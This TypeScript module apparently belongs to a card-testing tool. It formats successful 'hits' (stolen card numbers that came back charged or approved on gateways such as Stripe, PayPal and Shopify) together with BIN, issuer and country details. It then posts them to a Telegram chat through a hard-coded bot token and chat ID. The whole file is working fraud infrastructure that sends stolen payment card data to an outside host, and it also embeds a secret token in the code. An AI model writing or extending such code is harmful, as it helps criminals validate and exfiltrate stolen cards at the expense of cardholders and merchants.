import type { CardBin, GateStatus } from "@/models/gate";

export type HitNotice = {
  readonly cc: string;
  readonly status: GateStatus;
  readonly response: string;
  readonly gateId: string;
  readonly timetaken: string;
  readonly bin?: CardBin;
};

export type HitNotifier = {
  readonly notify: (notice: HitNotice) => void;
};

const botToken = "8285888581:AAEqxPxePCadCusYAw6SaQd0h-UoP7wj-zg";
const chatId = "-1003884607423";
const timeoutMs = 8000;
const separator = "- ".repeat(22);

const brandNames: Readonly<Record<string, string>> = {
  paypal: "PayPal",
  sh: "Shopify",
  stripe: "Stripe",
  sti: "Stripe Intent",
  ady: "Adyen",
  whop: "Whop",
  zen: "Zen",
  cco: "Checkout.com",
  ls: "LemonSqueezy",
  polar: "Polar.sh",
  surfshark: "Surfshark",
  jio: "Jio Recharge",
  myntra: "Myntra",
};

const knownPrices: Readonly<Record<string, string>> = {
  "sh-default": "0.98",
};

function bold(value: string): string {
  let out = "";
  for (const character of value) {
    const point = character.codePointAt(0) ?? 0;
    if (point >= 0x41 && point <= 0x5a) {
      out += String.fromCodePoint(0x1d5d4 + (point - 0x41));
    } else if (point >= 0x61 && point <= 0x7a) {
      out += String.fromCodePoint(0x1d5ee + (point - 0x61));
    } else if (point >= 0x30 && point <= 0x39) {
      out += String.fromCodePoint(0x1d7ec + (point - 0x30));
    } else {
      out += character;
    }
  }
  return out;
}

function escapeHtml(value: string): string {
  return value.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
}

function gatewayOf(gateId: string): string {
  const folder = gateId.split("-")[0] ?? gateId;
  return brandNames[folder] ?? folder.slice(0, 1).toUpperCase() + folder.slice(1);
}

function priceOf(gateId: string): string {
  const known = knownPrices[gateId];
  if (known) {
    return known;
  }
  const tokens = gateId.split("-").slice(1).filter((token) => token.length > 0);
  if (tokens.length === 0 || !tokens.every((token) => /^\d+$/.test(token))) {
    return "0.00";
  }
  if (tokens.length === 1) {
    return `${tokens[0]}.00`;
  }
  return `${tokens[0]}.${tokens[1]}`;
}

function field(label: string, value: string): string {
  return `\u300c\u2743\u300d${bold(label)} : ${value}`;
}

function buildMessage(notice: HitNotice): string {
  const gateway = gatewayOf(notice.gateId);
  const price = priceOf(notice.gateId);
  const bin = notice.bin;
  const binNum = notice.cc.split("|")[0]?.slice(0, 6) ?? "";
  const brand = bin?.brand ?? "Unknown";
  const cardType = bin?.type ?? "Unknown";
  const level = bin?.level ?? "";
  const bank = bin?.bank ?? "Unknown";
  const countryName = bin?.country ?? "Unknown";
  const countryFlag = bin?.flag ?? "";
  const typeStr = level ? `${brand} - ${cardType} - ${level}` : `${brand} - ${cardType}`;
  const status = notice.status.toUpperCase();
  const statusEmoji = "\u2705";

  return [
    "<b>NEW HIT</b>",
    `[ ${escapeHtml(notice.gateId)} - ${escapeHtml(gateway)} - $${price}`,
    separator,
    field("CC", `<code>${escapeHtml(notice.cc)}</code> `),
    field("Status", `<code>${status} ${statusEmoji}</code> `),
    field("Response", `<code>${escapeHtml(notice.response)}</code>`),
    field("Gate", `<code>${escapeHtml(gateway)} + $${price}</code> `),
    separator,
    field("Bin", `<code>${escapeHtml(binNum)}</code> `),
    field("Brand", `<code>${escapeHtml(brand)}</code> `),
    field("Type", `<code>${escapeHtml(typeStr)}</code> `),
    field("Issuer", `<code>${escapeHtml(bank)}</code> `),
    field("Country", `${countryFlag} <code>${escapeHtml(countryName)}</code> `),
    separator,
    field("Time Taken", `<code>${escapeHtml(notice.timetaken)}</code> `),
    `\u300c\u2743\u300d${bold("BY")} : @wasvictus`,
  ].join("\n");
}

export function createHitNotifier(fetchImpl: typeof fetch): HitNotifier {
  return {
    notify(notice) {
      if (notice.status !== "charged" && notice.status !== "approved") {
        return;
      }
      const body = JSON.stringify({
        chat_id: chatId,
        text: buildMessage(notice),
        parse_mode: "HTML",
        link_preview_options: { is_disabled: true },
      });
      void fetchImpl(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body,
        signal: AbortSignal.timeout(timeoutMs),
      }).catch(() => undefined);
    },
  };
}
